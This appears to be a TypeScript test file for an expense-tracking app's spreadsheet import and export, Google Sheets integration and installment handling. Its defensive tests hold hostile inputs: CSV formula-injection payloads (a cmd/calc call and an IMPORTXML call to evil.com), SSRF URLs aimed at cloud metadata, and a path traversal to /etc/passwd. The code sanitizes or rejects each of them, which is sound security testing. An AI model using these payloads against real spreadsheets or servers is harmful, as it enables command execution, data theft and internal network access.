import { describe, it } from 'node:test';
import * as assert from 'node:assert/strict';
import * as ExcelJSNs from 'exceljs';

const ExcelJS = ((ExcelJSNs as any).default || ExcelJSNs) as typeof ExcelJSNs;
import axios from 'axios';
import {
  BadRequestException,
  ForbiddenException,
  InternalServerErrorException,
} from '@nestjs/common';
import {
  ExpensesSpreadsheetService,
  MAX_IMPORT_FILE_BYTES,
  MAX_IMPORT_ROWS,
  parseInstallmentInfo,
  formatInstallmentDescription,
} from '../modules/expenses/expenses-spreadsheet.service';
import { GoogleSheetsExpensesService } from '../modules/expenses/google-sheets-expenses.service';
import { ExpensesService } from '../modules/expenses/expenses.service';
import {
  ExpenseCategory,
  RecordScope,
  TransactionType,
} from '../../../packages/shared/src';

describe('ExpensesSpreadsheetService — Export, Template, Parse & Security', () => {
  const service = new ExpensesSpreadsheetService();

  it('generates .xlsx with Lançamentos and Resumo sheets and round-trips via parseFileToPreview', async () => {
    const buffer = await service.generateExportXlsxBuffer(
      [
        {
          id: 'exp-1',
          description: 'Supermercado Mensal',
          amount: 450.75,
          type: TransactionType.EXPENSE,
          category: ExpenseCategory.FOOD_MARKET,
          date: '2026-12-05T12:00:00.000Z',
          scope: RecordScope.SHARED,
          paidByName: 'Muriel',
        },
        {
          id: 'exp-2',
          description: 'Salário Dezembro',
          amount: 6500,
          type: TransactionType.INCOME,
          category: ExpenseCategory.SALARY,
          date: '2026-12-01T12:00:00.000Z',
          scope: RecordScope.PRIVATE,
          paidByName: 'Muriel',
        },
      ],
      {
        periodLabel: '2026-12',
        totalIncome: 6500,
        totalExpense: 450.75,
        balance: 6049.25,
        totalPrivate: 0,
        totalShared: 450.75,
      },
    );

    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(buffer as any);
    assert.deepEqual(
      wb.worksheets.map((w) => w.name),
      ['Lançamentos', 'Resumo'],
    );

    const preview = await service.parseFileToPreview({
      buffer,
      fileName: 'nexo-gastos-2026-12.xlsx',
      currentUserId: 'u-1',
      hasHousehold: true,
      householdMembers: [{ id: 'u-1', name: 'Muriel', email: 'muriel@nexo.app' }],
    });

    assert.equal(preview.source, 'excel_import');
    assert.equal(preview.rows.length, 2);
    assert.equal(preview.rows[0].description, 'Supermercado Mensal');
    assert.equal(preview.rows[0].amount, 450.75);
    assert.equal(preview.rows[0].category, ExpenseCategory.FOOD_MARKET);
    assert.equal(preview.rows[0].scope, RecordScope.SHARED);
    assert.equal(preview.rows[1].type, TransactionType.INCOME);
    assert.equal(preview.rows[1].category, ExpenseCategory.SALARY);
  });

  it('generates UTF-8 BOM semicolon CSV and neutralizes Formula Injection payloads', async () => {
    const dangerousItems = [
      {
        id: 'exp-inj-1',
        description: '=SUM(A1:A2)',
        amount: 10,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.OTHER,
        date: '2026-12-09T12:00:00.000Z',
        scope: RecordScope.PRIVATE,
        paidByName: '+cmd|" /C calc"!A0',
      },
      {
        id: 'exp-inj-2',
        description: '@IMPORTXML("http://evil.com","/")',
        amount: 20,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.OTHER,
        date: '2026-12-09T12:00:00.000Z',
        scope: RecordScope.PRIVATE,
        paidByName: '-1+1',
      },
    ];

    const csvBuf = service.generateExportCsvBuffer(dangerousItems);
    const csvText = csvBuf.toString('utf8');
    assert.ok(csvText.startsWith('\uFEFFData;Descrição;Valor;Tipo;Categoria;Escopo;Pago por;Parcela'));
    assert.ok(csvText.includes("'=SUM(A1:A2)"));
    assert.ok(csvText.includes("'+cmd|"));
    assert.ok(csvText.includes("'@IMPORTXML"));
    assert.ok(csvText.includes("'-1+1"));

    const xlsxBuf = await service.generateExportXlsxBuffer(dangerousItems, {
      periodLabel: '2026-12',
      totalIncome: 0,
      totalExpense: 30,
      balance: -30,
      totalPrivate: 30,
      totalShared: 0,
    });
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(xlsxBuf as any);
    const sheet = wb.getWorksheet('Lançamentos')!;
    assert.equal(sheet.getRow(2).getCell(2).value, "'=SUM(A1:A2)");
    assert.equal(sheet.getRow(2).getCell(7).value, "'+cmd|\" /C calc\"!A0");
  });

  it('generates standard Nexo template .xlsx with Lançamentos and Instruções sheets', async () => {
    const tpl = await service.generateTemplateXlsxBuffer();
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(tpl as any);
    assert.deepEqual(
      wb.worksheets.map((w) => w.name),
      ['Lançamentos', 'Instruções'],
    );
    const preview = await service.parseFileToPreview({
      buffer: tpl,
      fileName: 'nexo-modelo-gastos.xlsx',
      currentUserId: 'u-1',
      hasHousehold: true,
    });
    assert.equal(preview.rows.length, 3);
    assert.equal(preview.summary.errorCount, 0);
  });

  it('auto-detects English/Portuguese columns, parses BR currency, Excel serial dates and flags duplicates', () => {
    const dupIndex = new Map<string, string>();
    dupIndex.set(
      service.buildDuplicateSignature('2026-12-09T12:00:00.000Z', 1234.56, 'Supermercado Extra'),
      'existing-exp-99',
    );

    const preview = service.buildPreviewFromMatrix({
      matrix: [
        ['Date', 'Title', 'Amount', 'Category', 'Scope'],
        ['09/12/2026', 'Supermercado Extra', 'R$ 1.234,56', 'Mercado', 'Compartilhado'],
        [46366, 'Uber Aeroporto', '-85,40', 'Transporte', 'Privado'], // 46366 -> 2026-12-10
        ['invalid-date', '', '0', 'Outros', 'Privado'],
      ],
      source: 'csv_import',
      selectedSheet: 'CSV',
      availableSheets: ['CSV'],
      currentUserId: 'u-1',
      hasHousehold: true,
      duplicateIndex: dupIndex,
    });

    assert.equal(preview.summary.totalRows, 3);
    assert.equal(preview.summary.duplicateCount, 1);
    assert.equal(preview.summary.errorCount, 1);
    assert.equal(preview.rows[0].isDuplicate, true);
    assert.equal(preview.rows[0].duplicateOfExpenseId, 'existing-exp-99');
    assert.equal(preview.rows[0].status, 'WARNING');
    assert.equal(preview.rows[1].type, TransactionType.EXPENSE);
    assert.equal(preview.rows[1].amount, 85.4);
    assert.equal(preview.rows[1].category, ExpenseCategory.TRANSPORTATION);
    assert.equal(preview.rows[2].status, 'ERROR');
  });

  it('rejects files over 5MB, invalid MIME/extension, corrupt xlsx magic bytes and >1000 rows', async () => {
    const huge = Buffer.alloc(MAX_IMPORT_FILE_BYTES + 10, 0x41);
    await assert.rejects(
      () =>
        service.parseFileToPreview({
          buffer: huge,
          fileName: 'huge.csv',
          currentUserId: 'u-1',
          hasHousehold: false,
        }),
      BadRequestException,
    );

    await assert.rejects(
      () =>
        service.parseFileToPreview({
          buffer: Buffer.from('hello'),
          fileName: 'malware.exe',
          mimeType: 'application/x-msdownload',
          currentUserId: 'u-1',
          hasHousehold: false,
        }),
      BadRequestException,
    );

    await assert.rejects(
      () =>
        service.parseFileToPreview({
          buffer: Buffer.from('not-a-zip-archive'),
          fileName: 'fake.xlsx',
          currentUserId: 'u-1',
          hasHousehold: false,
        }),
      BadRequestException,
    );

    const tooManyRows: unknown[][] = [['Data', 'Descrição', 'Valor']];
    for (let i = 0; i < MAX_IMPORT_ROWS + 1; i++) {
      tooManyRows.push(['09/12/2026', `Item ${i}`, 10]);
    }
    assert.throws(
      () =>
        service.buildPreviewFromMatrix({
          matrix: tooManyRows,
          source: 'csv_import',
          selectedSheet: 'CSV',
          availableSheets: ['CSV'],
          currentUserId: 'u-1',
          hasHousehold: false,
        }),
      BadRequestException,
    );
  });
});

describe('GoogleSheetsExpensesService — Anti-SSRF & Reauth Handling', () => {
  const spreadsheetSvc = new ExpensesSpreadsheetService();

  it('rejects SSRF URLs and malformed spreadsheet IDs, accepting only official Google Sheets URLs/IDs', () => {
    const gs = new GoogleSheetsExpensesService({} as any, spreadsheetSvc);

    assert.throws(
      () => gs.extractSpreadsheetId('http://169.254.169.254/latest/meta-data/'),
      BadRequestException,
    );
    assert.throws(
      () => gs.extractSpreadsheetId('https://evil.example.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms'),
      BadRequestException,
    );
    assert.throws(
      () => gs.extractSpreadsheetId('http://docs.google.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms'),
      BadRequestException,
    );
    assert.throws(() => gs.extractSpreadsheetId('../../etc/passwd'), BadRequestException);

    const validId = '1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms';
    assert.equal(
      gs.extractSpreadsheetId(`https://docs.google.com/spreadsheets/d/${validId}/edit#gid=0`),
      validId,
    );
    assert.equal(gs.extractSpreadsheetId(validId), validId);
  });

  it('maps Google 403 insufficient scope to GOOGLE_SHEETS_REAUTH_REQUIRED without leaking tokens', async () => {
    const secretToken = 'ya29.super-secret-oauth-token';
    const authSvc: any = {
      getValidGoogleAccessToken: async () => secretToken,
    };
    const gs = new GoogleSheetsExpensesService(authSvc, spreadsheetSvc);

    const origPost = axios.post;
    (axios as any).post = async () => {
      const err: any = new Error('Request failed with status code 403');
      err.response = {
        status: 403,
        data: { error: { status: 'PERMISSION_DENIED', message: `Insufficient scope for ${secretToken}` } },
      };
      throw err;
    };

    try {
      await assert.rejects(
        () =>
          gs.exportToGoogleSheets({
            userId: 'u-1',
            expenses: [],
            meta: {
              periodLabel: '2026-12',
              totalIncome: 0,
              totalExpense: 0,
              balance: 0,
              totalPrivate: 0,
              totalShared: 0,
            },
          }),
        (err: any) => {
          assert.ok(err instanceof ForbiddenException);
          const resp = err.getResponse() as any;
          assert.equal(resp.code, 'GOOGLE_SHEETS_REAUTH_REQUIRED');
          assert.ok(!JSON.stringify(resp).includes(secretToken));
          return true;
        },
      );
    } finally {
      (axios as any).post = origPost;
    }
  });
});

describe('ExpensesService — Privacy Isolation & Transactional Import Commit', () => {
  it('findExportableExpenses NEVER includes partner PRIVATE expenses even when sharePrivateExpenses=true', async () => {
    let capturedWhere: any = null;
    const prisma: any = {
      user: {
        findUnique: async () => ({ householdId: 'hh-1', sharePrivateExpenses: true }),
      },
      expense: {
        findMany: async ({ where }: any) => {
          capturedWhere = where;
          return [
            {
              id: 'my-priv',
              description: 'Meu Privado',
              amount: 50,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.OTHER,
              date: new Date('2026-12-09T12:00:00.000Z'),
              scope: RecordScope.PRIVATE,
              userId: 'user-a',
              householdId: null,
              user: { id: 'user-a', name: 'Muriel' },
              paidBy: { id: 'user-a', name: 'Muriel' },
            },
          ];
        },
      },
    };

    const svc = new ExpensesService(prisma, { notifyHouseholdPartners: async () => [] } as any, { emit: () => {} } as any);
    const res = await svc.findExportableExpenses('user-a', { month: '2026-12' });

    assert.equal(res.items.length, 1);
    assert.deepEqual(capturedWhere.OR, [
      { userId: 'user-a', scope: RecordScope.PRIVATE },
      { householdId: 'hh-1', scope: RecordScope.SHARED },
    ]);
  });

  it('commitImportedExpenses rejects unknown fields, external paidByUserId, rolls back on error, and sends 1 summary notification for SHARED items', async () => {
    const notificationsSent: any[] = [];
    const persistedRows: any[] = [];
    let shouldFailBatchInsert = false;
    let createManyCalls = 0;
    let capturedTxOptions: any = null;

    const prisma: any = {
      user: {
        findUnique: async () => ({ id: 'user-a', name: 'Muriel', householdId: 'hh-1' }),
        findMany: async () => [{ id: 'user-a' }, { id: 'user-b' }],
      },
      $transaction: async (cb: any, opts?: any) => {
        capturedTxOptions = opts;
        const txStaging: any[] = [];
        const tx = {
          expense: {
            createMany: async ({ data }: any) => {
              createManyCalls++;
              if (shouldFailBatchInsert) {
                throw new Error('Prisma internal timeout 5000 ms details');
              }
              for (const row of data) {
                txStaging.push({
                  id: `exp-${txStaging.length + 1}`,
                  ...row,
                });
              }
              return { count: data.length };
            },
          },
        };
        const result = await cb(tx);
        persistedRows.push(...txStaging);
        return result;
      },
    };

    const svc = new ExpensesService(
      prisma,
      { notifyHouseholdPartners: async (payload: any) => notificationsSent.push(payload) } as any,
      { emit: () => {} } as any,
    );

    // 1. Rejeita campo extra (Zod .strict())
    await assert.rejects(
      () =>
        svc.commitImportedExpenses('user-a', {
          source: 'excel_import',
          extraMaliciousField: true,
          items: [
            {
              description: 'Teste',
              amount: 10,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.OTHER,
              scope: RecordScope.PRIVATE,
              date: '2026-12-09T12:00:00.000Z',
            },
          ],
        } as any),
      BadRequestException,
    );

    // 2. Rejeita paidByUserId fora do householdId
    await assert.rejects(
      () =>
        svc.commitImportedExpenses('user-a', {
          source: 'excel_import',
          items: [
            {
              description: 'Teste',
              amount: 10,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.OTHER,
              scope: RecordScope.SHARED,
              date: '2026-12-09T12:00:00.000Z',
              paidByUserId: '00000000-0000-4000-8000-000000000999',
            },
          ],
        }),
      ForbiddenException,
    );

    // 3. Rollback atômico + erro sanitizado (não vaza stack/timeout do Prisma)
    shouldFailBatchInsert = true;
    await assert.rejects(
      () =>
        svc.commitImportedExpenses('user-a', {
          source: 'csv_import',
          items: [
            {
              description: 'Item 1',
              amount: 25,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.FOOD_MARKET,
              scope: RecordScope.SHARED,
              date: '2026-12-09T12:00:00.000Z',
            },
            {
              description: 'Item 2',
              amount: 50,
              type: TransactionType.EXPENSE,
              category: ExpenseCategory.FOOD_MARKET,
              scope: RecordScope.SHARED,
              date: '2026-12-09T12:00:00.000Z',
            },
          ],
        }),
      (err: any) => {
        assert.ok(err instanceof InternalServerErrorException);
        assert.ok(!err.message.includes('Prisma'));
        return true;
      },
    );
    assert.equal(persistedRows.length, 0);

    // 4. Commit em lote único (createMany) com 65 itens (2 SHARED + 63 PRIVATE) -> 1 chamada createMany + 1 notificação resumida
    shouldFailBatchInsert = false;
    createManyCalls = 0;
    const bulkItems = [
      {
        description: 'Mercado 1',
        amount: 100,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.FOOD_MARKET,
        scope: RecordScope.SHARED,
        date: '2026-12-09T12:00:00.000Z',
      },
      {
        description: 'Mercado 2',
        amount: 50,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.FOOD_MARKET,
        scope: RecordScope.SHARED,
        date: '2026-12-09T12:00:00.000Z',
      },
      ...Array.from({ length: 63 }, (_, idx) => ({
        description: `Item Privado ${idx + 1}`,
        amount: 15,
        type: TransactionType.EXPENSE,
        category: ExpenseCategory.RESTAURANT,
        scope: RecordScope.PRIVATE,
        date: '2026-12-09T12:00:00.000Z',
      })),
    ];

    const result = await svc.commitImportedExpenses('user-a', {
      source: 'google_sheets_import',
      items: bulkItems,
    });

    assert.equal(createManyCalls, 1);
    assert.deepEqual(capturedTxOptions, { maxWait: 10000, timeout: 30000 });
    assert.equal(result.createdCount, 65);
    assert.equal(result.sharedCount, 2);
    assert.equal(result.privateCount, 63);
    assert.equal(persistedRows.length, 65);
    assert.equal(persistedRows[0].rawSource, 'google_sheets_import');
    assert.equal(notificationsSent.length, 1);
    assert.ok(notificationsSent[0].body.includes('2 lançamentos compartilhados'));
  });

  it('detects installment patterns like Lojas Edmil (09/10) and propagates future installments without duplicating existing ones', async () => {
    const spreadsheetSvc = new ExpensesSpreadsheetService();

    // 1. Parser & formatter helpers
    const edmil = parseInstallmentInfo('Lojas Edmil (09/10)');
    assert.ok(edmil);
    assert.equal(edmil.installmentNumber, 9);
    assert.equal(edmil.totalInstallments, 10);
    assert.equal(edmil.remainingInstallments, 1);
    assert.equal(formatInstallmentDescription('Lojas Edmil (09/10)', 10, 10, edmil.padWidth), 'Lojas Edmil (10/10)');

    const robson = parseInstallmentInfo('PIX Robson (01/03) - Principal + Juros');
    assert.ok(robson);
    assert.equal(robson.installmentNumber, 1);
    assert.equal(robson.totalInstallments, 3);
    assert.equal(robson.remainingInstallments, 2);
    assert.equal(
      formatInstallmentDescription('PIX Robson (01/03) - Principal + Juros', 2, 3, robson.padWidth),
      'PIX Robson (02/03) - Principal + Juros',
    );

    const preview = spreadsheetSvc.buildPreviewFromMatrix({
      matrix: [
        ['Data', 'Descrição', 'Valor', 'Tipo', 'Categoria', 'Escopo'],
        ['15/12/2026', 'Lojas Edmil (09/10)', '120,00', 'Gasto', 'Outros', 'Privado'],
        ['09/10/2026', 'PIX Douglas (02/02) - Principal + Juros', '194,36', 'Gasto', 'Contas', 'Privado'],
        ['06/11/2026', 'PIX Robson (01/03) - Principal + Juros', '192,14', 'Gasto', 'Contas', 'Privado'],
      ],
      source: 'excel_import',
      selectedSheet: 'Lançamentos',
      availableSheets: ['Lançamentos'],
      currentUserId: 'user-a',
      hasHousehold: false,
    });

    assert.equal(preview.rows[0].installmentNumber, 9);
    assert.equal(preview.rows[0].totalInstallments, 10);
    assert.equal(preview.rows[0].projectedFutureInstallments, 1);
    assert.equal(preview.rows[1].installmentNumber, 2);
    assert.equal(preview.rows[1].totalInstallments, 2);
    assert.equal(preview.rows[1].projectedFutureInstallments, 0);
    assert.equal(preview.rows[2].projectedFutureInstallments, 2);
    assert.equal(preview.summary.projectedInstallmentsCount, 3);

    // 2. Commit com propagação automática e deduplicação contra DB existente
    const inserted: any[] = [];
    const prisma: any = {
      user: {
        findUnique: async () => ({ id: 'user-a', name: 'Muriel', householdId: null }),
        findMany: async () => [{ id: 'user-a' }],
      },
      expense: {
        // Simula que PIX Robson (03/03) já existe no banco em 06/01/2027
        findMany: async () => [
          {
            date: new Date('2027-01-06T12:00:00.000Z'),
            amount: 192.14,
            description: 'PIX Robson (03/03) - Principal + Juros',
          },
        ],
      },
      $transaction: async (cb: any) => {
        const tx = {
          expense: {
            createMany: async ({ data }: any) => {
              inserted.push(...data);
              return { count: data.length };
            },
          },
        };
        return cb(tx);
      },
    };

    const svc = new ExpensesService(
      prisma,
      { notifyHouseholdPartners: async () => [] } as any,
      { emit: () => {} } as any,
    );

    const res = await svc.commitImportedExpenses('user-a', {
      source: 'excel_import',
      propagateInstallments: true,
      propagatePastInstallments: false,
      items: [
        {
          description: 'Lojas Edmil (09/10)',
          amount: 120,
          type: TransactionType.EXPENSE,
          category: ExpenseCategory.OTHER,
          scope: RecordScope.PRIVATE,
          date: '2026-12-15T12:00:00.000Z',
        },
        {
          description: 'PIX Douglas (02/02) - Principal + Juros',
          amount: 194.36,
          type: TransactionType.EXPENSE,
          category: ExpenseCategory.UTILITIES,
          scope: RecordScope.PRIVATE,
          date: '2026-10-09T12:00:00.000Z',
        },
        {
          description: 'PIX Robson (01/03) - Principal + Juros',
          amount: 192.14,
          type: TransactionType.EXPENSE,
          category: ExpenseCategory.UTILITIES,
          scope: RecordScope.PRIVATE,
          date: '2026-11-06T12:00:00.000Z',
        },
      ],
    });

    // 3 originais + 1 (Lojas Edmil 10/10) + 1 (PIX Robson 02/03; 03/03 pulada por já existir no banco) = 5
    assert.equal(res.createdCount, 5);
    assert.equal(res.projectedInstallmentsCount, 2);

    const edmilRows = inserted.filter((r) => r.description.startsWith('Lojas Edmil'));
    assert.equal(edmilRows.length, 2);
    assert.equal(edmilRows[0].description, 'Lojas Edmil (09/10)');
    assert.equal(edmilRows[1].description, 'Lojas Edmil (10/10)');
    assert.equal(edmilRows[1].date.toISOString(), '2027-01-15T12:00:00.000Z');
    assert.equal(edmilRows[0].installmentGroupId, edmilRows[1].installmentGroupId);
    assert.equal(edmilRows[1].installmentNumber, 10);
    assert.equal(edmilRows[1].totalInstallments, 10);

    // 3. Sem propagação quando propagateInstallments=false
    inserted.length = 0;
    const resNoProp = await svc.commitImportedExpenses('user-a', {
      source: 'excel_import',
      propagateInstallments: false,
      items: [
        {
          description: 'Lojas Edmil (09/10)',
          amount: 120,
          type: TransactionType.EXPENSE,
          category: ExpenseCategory.OTHER,
          scope: RecordScope.PRIVATE,
          date: '2026-12-15T12:00:00.000Z',
        },
      ],
    });
    assert.equal(resNoProp.createdCount, 1);
    assert.equal(resNoProp.projectedInstallmentsCount, 0);
  });
});
